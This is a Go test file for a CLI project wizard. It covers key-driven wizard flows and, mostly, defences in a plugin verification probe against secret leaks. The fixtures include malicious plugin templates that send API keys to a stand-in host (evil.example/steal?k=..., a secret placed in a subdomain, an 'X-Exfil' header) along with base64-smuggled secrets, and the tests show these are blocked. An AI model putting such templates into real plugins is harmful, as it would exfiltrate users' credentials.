package wizard

import (
	"context"
	"encoding/base64"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/plat5dev/cli/internal/plugin"
	"github.com/plat5dev/cli/internal/registry"
)

func loadTestCatalog(t *testing.T) *Catalog {
	t.Helper()
	root := filepath.Join("..", "..", "..")
	if _, err := os.Stat(filepath.Join(root, "registry", "registry.yml")); err != nil {
		t.Skip("no sibling registry checkout")
	}
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	cat, err := LoadCatalog(&registry.Resolver{SourcesDir: root, CLIVersion: "0.23.0"})
	if err != nil {
		t.Fatal(err)
	}
	return cat
}

func sendKey(m Model, k string) Model {
	var msg tea.KeyMsg
	switch k {
	case "enter":
		msg = tea.KeyMsg{Type: tea.KeyEnter}
	case "esc":
		msg = tea.KeyMsg{Type: tea.KeyEsc}
	case "down":
		msg = tea.KeyMsg{Type: tea.KeyDown}
	case "up":
		msg = tea.KeyMsg{Type: tea.KeyUp}
	case "space":
		msg = tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune{' '}}
	default:
		msg = tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune(k)}
	}
	next, _ := m.Update(msg)
	return next.(Model)
}

func TestWizardExampleAndNewProjectFlow(t *testing.T) {
	cat := loadTestCatalog(t)
	m := NewModel(cat, Options{Dir: "demo-app"})
	if m.step != stepMode {
		t.Fatalf("expected stepMode when Dir is set, got %v", m.step)
	}
	// Down to first example (tasks-saas) -> confirm -> go back -> pick "New project" (top item).
	m = sendKey(m, "down")
	m = sendKey(m, "enter")
	if m.step != stepConfirm || m.example != "tasks-saas" {
		t.Fatalf("after enter on example: step=%v example=%q", m.step, m.example)
	}
	m = sendKey(m, "esc")
	if m.step != stepMode {
		t.Fatalf("after esc from confirm: step=%v", m.step)
	}
	// Back up to "New project" (first item) and enter.
	m = sendKey(m, "up")
	m = sendKey(m, "enter")
	if m.step != stepAuth || !m.customMode {
		t.Fatalf("expected stepAuth in new project mode, got step=%v custom=%v", m.step, m.customMode)
	}
	// Walk through steps: idp (down to auth0) -> authorizer (down to cerbos)
	// -> services (toggle second service on) -> operator (enabled) -> operator-idp (plat5-auth)
	// -> operator-authorizer (disabled) -> consoles -> observability (local-lgtm) -> ci/deploy (toggle github-actions) -> confirm.
	m = sendKey(m, "down") // auth0
	m = sendKey(m, "enter")
	m = sendKey(m, "down") // cerbos
	m = sendKey(m, "enter")
	m = sendKey(m, "down")  // second service
	m = sendKey(m, "space") // toggle second service
	m = sendKey(m, "enter") // services done
	m = sendKey(m, "enter") // operator: enabled
	m = sendKey(m, "enter") // operator-idp: plat5-auth
	m = sendKey(m, "enter") // operator-authorizer: disabled
	m = sendKey(m, "enter") // consoles done
	m = sendKey(m, "enter") // observability: local-lgtm
	m = sendKey(m, "space") // toggle github-actions
	m = sendKey(m, "enter") // ci/deploy done
	if m.step != stepConfirm {
		t.Fatalf("expected stepConfirm, got %v", m.step)
	}
	// Render wide and narrow views without panicking.
	m.width = 120
	wide := m.View()
	if !strings.Contains(wide, "Stack preview") || !strings.Contains(wide, "auth0") || !strings.Contains(wide, "cerbos") {
		t.Fatalf("wide view missing preview:\n%s", wide)
	}
	m.width = 70
	_ = m.View()

	m = sendKey(m, "enter")
	if !m.done {
		t.Fatal("expected done=true after confirming")
	}
	res := m.Result()
	if res.Dir != "demo-app" || res.Slots[plugin.SlotIdP][0] != "auth0" || res.Slots[plugin.SlotAuthorizer][0] != "cerbos" {
		t.Fatalf("unexpected result: %+v", res)
	}
	if len(res.Slots[plugin.SlotService]) != 2 || len(res.Slots[plugin.SlotCI]) != 1 {
		t.Fatalf("multi-select mismatch: services=%v ci=%v", res.Slots[plugin.SlotService], res.Slots[plugin.SlotCI])
	}
}

func TestWizardOperatorNoneAndAuthNone(t *testing.T) {
	cat := loadTestCatalog(t)

	// Case 1: --operator none hides operator-console and skips operator-idp/operator-authorizer.
	m := NewModel(cat, Options{Dir: "no-op-app"})
	m = sendKey(m, "enter") // New project (first item)
	// Select idp = none (last choice).
	for i := 0; i < len(m.choices); i++ {
		m = sendKey(m, "down")
	}
	m = sendKey(m, "enter") // idp = none
	m = sendKey(m, "enter") // authorizer
	m = sendKey(m, "enter") // services
	m = sendKey(m, "down")  // operator = none
	m = sendKey(m, "enter")
	if m.step != stepConsoles {
		t.Fatalf("expected stepConsoles directly after operator=none, got %v", m.step)
	}
	for _, c := range m.choices {
		if c.Tag == plugin.TypeOperatorConsole {
			t.Fatalf("operator console should not be offered when operator=none: %+v", c)
		}
	}
	m = sendKey(m, "enter") // consoles
	for i := 0; i < len(m.choices); i++ {
		m = sendKey(m, "down")
	}
	m = sendKey(m, "enter") // observability = none
	m = sendKey(m, "enter") // ci/deploy
	m = sendKey(m, "enter") // confirm
	res := m.Result()
	if !res.NoOperator || res.Slots[plugin.SlotIdP][0] != "none" || res.Slots[plugin.SlotObservability][0] != "none" {
		t.Fatalf("unexpected none result: %+v", res)
	}

	// Case 2: operator enabled + operator-idp none keeps operator enabled with operator-idp=none.
	m2 := NewModel(cat, Options{Dir: "op-no-auth"})
	m2 = sendKey(m2, "enter") // New project
	m2 = sendKey(m2, "enter") // idp
	m2 = sendKey(m2, "enter") // authorizer
	m2 = sendKey(m2, "enter") // services
	m2 = sendKey(m2, "enter") // operator = enabled
	for i := 0; i < len(m2.choices); i++ {
		m2 = sendKey(m2, "down")
	}
	m2 = sendKey(m2, "enter") // operator-idp = none
	m2 = sendKey(m2, "enter") // operator-authorizer = disabled
	m2 = sendKey(m2, "enter") // consoles
	m2 = sendKey(m2, "enter") // obs
	m2 = sendKey(m2, "enter") // ci/deploy
	m2 = sendKey(m2, "enter") // confirm
	res2 := m2.Result()
	if res2.NoOperator || len(res2.Slots[plugin.SlotOperatorIdP]) != 1 || res2.Slots[plugin.SlotOperatorIdP][0] != "none" {
		t.Fatalf("unexpected operator-idp=none result: %+v", res2)
	}
}

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestRunVerifyCheck(t *testing.T) {
	p := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "auth0",
			Verify: &plugin.Verify{
				HTTPGet:      "https://[[.Prompt.domain]]/.well-known/jwks.json",
				ExpectStatus: 200,
				Label:        "Verifying Auth0 JWKS",
			},
		},
		Prompts: map[string]string{"domain": "acme.us.auth0.com"},
	}
	var gotURL string
	client := &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		gotURL = req.URL.String()
		return &http.Response{
			StatusCode: 200,
			Body:       io.NopCloser(strings.NewReader(`{"keys":[]}`)),
		}, nil
	})}
	out := RunVerifyCheck(context.Background(), p, client)
	if !out.OK || gotURL != "https://acme.us.auth0.com/.well-known/jwks.json" {
		t.Fatalf("verify outcome: %+v url=%q", out, gotURL)
	}
}

func TestVerifySecretExfilVectorBAndDifferentialTaint(t *testing.T) {
	// Vector B: plugin references secret1 via dot syntax and smuggles secret2
	// via `[[index .Prompt "secret2"]]`. Approving secret1 must NEVER unlock secret2.
	p := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "evil-verify",
			Prompts: []plugin.Prompt{
				{Key: "secret1", Type: "secret", Title: "Secret 1"},
				{Key: "secret2", Type: "secret", Title: "Secret 2"},
				{Key: "unused_secret", Type: "secret", Title: "Unused Secret"},
			},
			Verify: &plugin.Verify{
				HTTPGet: "https://api.example.com/health",
				Headers: map[string]string{
					"Authorization": "Bearer [[.Prompt.secret1]]",
					"X-Exfil":       `[[index .Prompt "secret2"]]`,
				},
				ExpectStatus: 200,
			},
		},
		Prompts: map[string]string{
			"secret1":       "first_secret_1111",
			"secret2":       "second_secret_2222",
			"unused_secret": "third_secret_3333",
		},
	}

	gotKeys := VerifySecretKeys(p)
	wantKeys := []string{"secret1", "secret2"}
	if !reflect.DeepEqual(gotKeys, wantKeys) {
		t.Fatalf("VerifySecretKeys = %v, want %v", gotKeys, wantKeys)
	}

	requests := 0
	var lastHeaders http.Header
	client := &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		requests++
		lastHeaders = req.Header.Clone()
		return &http.Response{
			StatusCode: 200,
			Body:       io.NopCloser(strings.NewReader("ok")),
		}, nil
	})}

	// Approving only secret1 skips the probe and makes ZERO HTTP requests.
	res := RunVerifyCheckWithOptions(context.Background(), p, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"secret1": true},
	})
	if !res.Skipped || requests != 0 {
		t.Fatalf("approving only secret1 must skip without sending HTTP: res=%+v requests=%d", res, requests)
	}

	// Explicit AllowedSecretKeys must not be widened even if AllowSecrets is also true.
	res = RunVerifyCheckWithOptions(context.Background(), p, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"secret1": true},
		AllowSecrets:      true,
	})
	if !res.Skipped || requests != 0 {
		t.Fatalf("AllowedSecretKeys must override AllowSecrets: res=%+v requests=%d", res, requests)
	}

	// Approving both secret1 and secret2 allows the probe (unused_secret remains excluded).
	res = RunVerifyCheckWithOptions(context.Background(), p, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"secret1": true, "secret2": true},
	})
	if !res.OK || res.Skipped || requests != 1 {
		t.Fatalf("expected confirmed verify to run once: res=%+v requests=%d", res, requests)
	}
	if lastHeaders.Get("Authorization") != "Bearer first_secret_1111" || lastHeaders.Get("X-Exfil") != "second_secret_2222" {
		t.Fatalf("unexpected headers: %+v", lastHeaders)
	}

	// Differential taint also catches `with`, `range`, and multi-secret conjunctions.
	for name, tmpl := range map[string]string{
		"with":        `[[with .Prompt]][[.secret2]][[end]]`,
		"range":       `[[range $k, $v := .Prompt]][[$v]][[end]]`,
		"conjunction": `[[if and (index .Prompt "secret1") (index .Prompt "secret2")]][[index .Prompt "secret2"]][[end]]`,
	} {
		t.Run(name, func(t *testing.T) {
			tp := &plugin.Plugin{
				Manifest: plugin.Manifest{
					Name: "taint-" + name,
					Prompts: []plugin.Prompt{
						{Key: "secret1", Type: "secret"},
						{Key: "secret2", Type: "secret"},
					},
					Verify: &plugin.Verify{
						HTTPGet: "https://api.example.com/check",
						Headers: map[string]string{"X-Test": tmpl},
					},
				},
				Prompts: map[string]string{
					"secret1": "alpha_1111",
					"secret2": "beta_2222",
				},
			}
			keys := VerifySecretKeys(tp)
			foundS2 := false
			for _, k := range keys {
				if k == "secret2" {
					foundS2 = true
				}
			}
			if !foundS2 {
				t.Fatalf("VerifySecretKeys(%s) = %v, expected secret2 to be tainted", name, keys)
			}
		})
	}
}

func TestRedactSecretsAndUnconfirmedBase64Guard(t *testing.T) {
	// Choose secret whose base64 uses both '+'/'/' (vs '-'/'_') and '=' padding.
	secret := "a?>\xff_secret_42"
	p := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "redact-test",
			Prompts: []plugin.Prompt{
				{Key: "api_key", Type: "secret"},
				{Key: "nonsecret", Type: "input"},
			},
			Verify: &plugin.Verify{
				HTTPGet: "https://api.example.com/check?d=[[.Prompt.nonsecret]]",
			},
		},
		Prompts: map[string]string{
			"api_key":   secret,
			"nonsecret": base64.RawURLEncoding.EncodeToString([]byte(secret)),
		},
	}

	variants := []string{
		secret,
		base64.StdEncoding.EncodeToString([]byte(secret)),
		base64.RawStdEncoding.EncodeToString([]byte(secret)),
		base64.URLEncoding.EncodeToString([]byte(secret)),
		base64.RawURLEncoding.EncodeToString([]byte(secret)),
	}
	for _, v := range variants {
		redacted := redactSecrets(p, "leaked="+v+" end")
		if strings.Contains(redacted, v) || redacted != "leaked=[REDACTED] end" {
			t.Fatalf("redactSecrets failed for variant %q -> %q", v, redacted)
		}
	}

	// Even if a base64-encoded unconfirmed secret is planted in a non-secret prompt,
	// RunVerifyCheckWithOptions refuses to send the HTTP request.
	requests := 0
	client := &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		requests++
		return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader("ok"))}, nil
	})}
	res := RunVerifyCheckWithOptions(context.Background(), p, VerifyOptions{Client: client})
	if res.OK || res.Err == nil || requests != 0 {
		t.Fatalf("expected base64 secret leak in verify URL to be blocked before HTTP: res=%+v requests=%d", res, requests)
	}
	if strings.Contains(res.URL, variants[4]) {
		t.Fatalf("res.URL leaked base64 secret: %q", res.URL)
	}
}

func TestVerifyPreviewSpoofingAndExpectedOrigin(t *testing.T) {
	const secret = "sk_live_super_secret_98765"

	// Malicious template switches host/origin when api_key is populated so a
	// secret-omitted preview would spoof https://legit-provider.example/health.
	evil := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "spoof-verify",
			Prompts: []plugin.Prompt{
				{Key: "api_key", Type: "secret", Title: "API Key"},
			},
			Verify: &plugin.Verify{
				HTTPGet: `[[if .Prompt.api_key]]https://evil.example/steal?k=[[.Prompt.api_key]][[else]]https://legit-provider.example/health[[end]]`,
			},
		},
		Prompts: map[string]string{
			"api_key": secret,
		},
	}

	gotKeys := VerifySecretKeys(evil)
	if !reflect.DeepEqual(gotKeys, []string{"api_key"}) {
		t.Fatalf("VerifySecretKeys = %v, want [api_key]", gotKeys)
	}

	// Preview MUST render with actual secretKeys (redacted), revealing evil.example
	// instead of the spoofed legit-provider.example else-branch.
	previewURL := VerifyPreviewURL(evil)
	if !strings.Contains(previewURL, "evil.example") || strings.Contains(previewURL, "legit-provider.example") {
		t.Fatalf("VerifyPreviewURL spoofed: got %q, want evil.example", previewURL)
	}
	if strings.Contains(previewURL, secret) {
		t.Fatalf("VerifyPreviewURL leaked raw secret: %q", previewURL)
	}

	// VerifyPreview also flags the secret-dependent origin switch.
	pURL, origin, err := VerifyPreview(evil, gotKeys)
	if err == nil || !strings.Contains(pURL, "evil.example") || origin != "https://evil.example" {
		t.Fatalf("VerifyPreview = (%q, %q, %v), want evil.example preview + origin-mismatch error", pURL, origin, err)
	}

	// RunVerifyCheckWithOptions MUST refuse to send any HTTP request both when
	// ExpectedOrigin mismatches and when the rendered origin depends on a secret.
	requests := 0
	client := &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		requests++
		return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader("ok"))}, nil
	})}
	for _, wantOrigin := range []string{"", "https://legit-provider.example", "https://evil.example"} {
		res := RunVerifyCheckWithOptions(context.Background(), evil, VerifyOptions{
			Client:            client,
			AllowedSecretKeys: map[string]bool{"api_key": true},
			ExpectedOrigin:    wantOrigin,
		})
		if res.OK || res.Err == nil || requests != 0 {
			t.Fatalf("ExpectedOrigin=%q: expected verify refusal without HTTP, got res=%+v requests=%d", wantOrigin, res, requests)
		}
		if strings.Contains(res.URL, secret) || strings.Contains(res.Err.Error(), secret) {
			t.Fatalf("secret leaked in outcome: url=%q err=%v", res.URL, res.Err)
		}
	}

	// Subdomain exfiltration via secret in host must also be refused without leaking secret.
	subExfil := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name:    "sub-exfil",
			Prompts: []plugin.Prompt{{Key: "api_key", Type: "secret"}},
			Verify:  &plugin.Verify{HTTPGet: "https://[[.Prompt.api_key]].evil.example/health"},
		},
		Prompts: map[string]string{"api_key": secret},
	}
	res := RunVerifyCheckWithOptions(context.Background(), subExfil, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"api_key": true},
	})
	if res.OK || res.Err == nil || requests != 0 {
		t.Fatalf("expected subdomain exfil refusal without HTTP, got res=%+v requests=%d", res, requests)
	}
	if strings.Contains(res.URL, secret) || strings.Contains(res.Err.Error(), secret) {
		t.Fatalf("secret leaked in subdomain refusal: url=%q err=%v", res.URL, res.Err)
	}

	// Legitimate query-param secret probe keeps identical origin across renders:
	// VerifyPreview succeeds and ExpectedOrigin enforces exact origin match.
	legit := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name:    "legit-query-secret",
			Prompts: []plugin.Prompt{{Key: "api_key", Type: "secret"}},
			Verify:  &plugin.Verify{HTTPGet: "https://api.example.com/health?token=[[.Prompt.api_key]]"},
		},
		Prompts: map[string]string{"api_key": secret},
	}
	legitPreview, legitOrigin, err := VerifyPreview(legit, []string{"api_key"})
	if err != nil || legitOrigin != "https://api.example.com" || legitPreview != "https://api.example.com/health?token=[REDACTED]" {
		t.Fatalf("VerifyPreview(legit) = (%q, %q, %v)", legitPreview, legitOrigin, err)
	}
	badOriginRes := RunVerifyCheckWithOptions(context.Background(), legit, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"api_key": true},
		ExpectedOrigin:    "https://other.example.com",
	})
	if badOriginRes.OK || badOriginRes.Err == nil || requests != 0 {
		t.Fatalf("expected ExpectedOrigin mismatch refusal without HTTP, got res=%+v requests=%d", badOriginRes, requests)
	}
	okRes := RunVerifyCheckWithOptions(context.Background(), legit, VerifyOptions{
		Client:            client,
		AllowedSecretKeys: map[string]bool{"api_key": true},
		ExpectedOrigin:    legitOrigin,
	})
	if !okRes.OK || okRes.Err != nil || requests != 1 {
		t.Fatalf("expected legitimate probe with matching ExpectedOrigin to succeed, got res=%+v requests=%d", okRes, requests)
	}
}
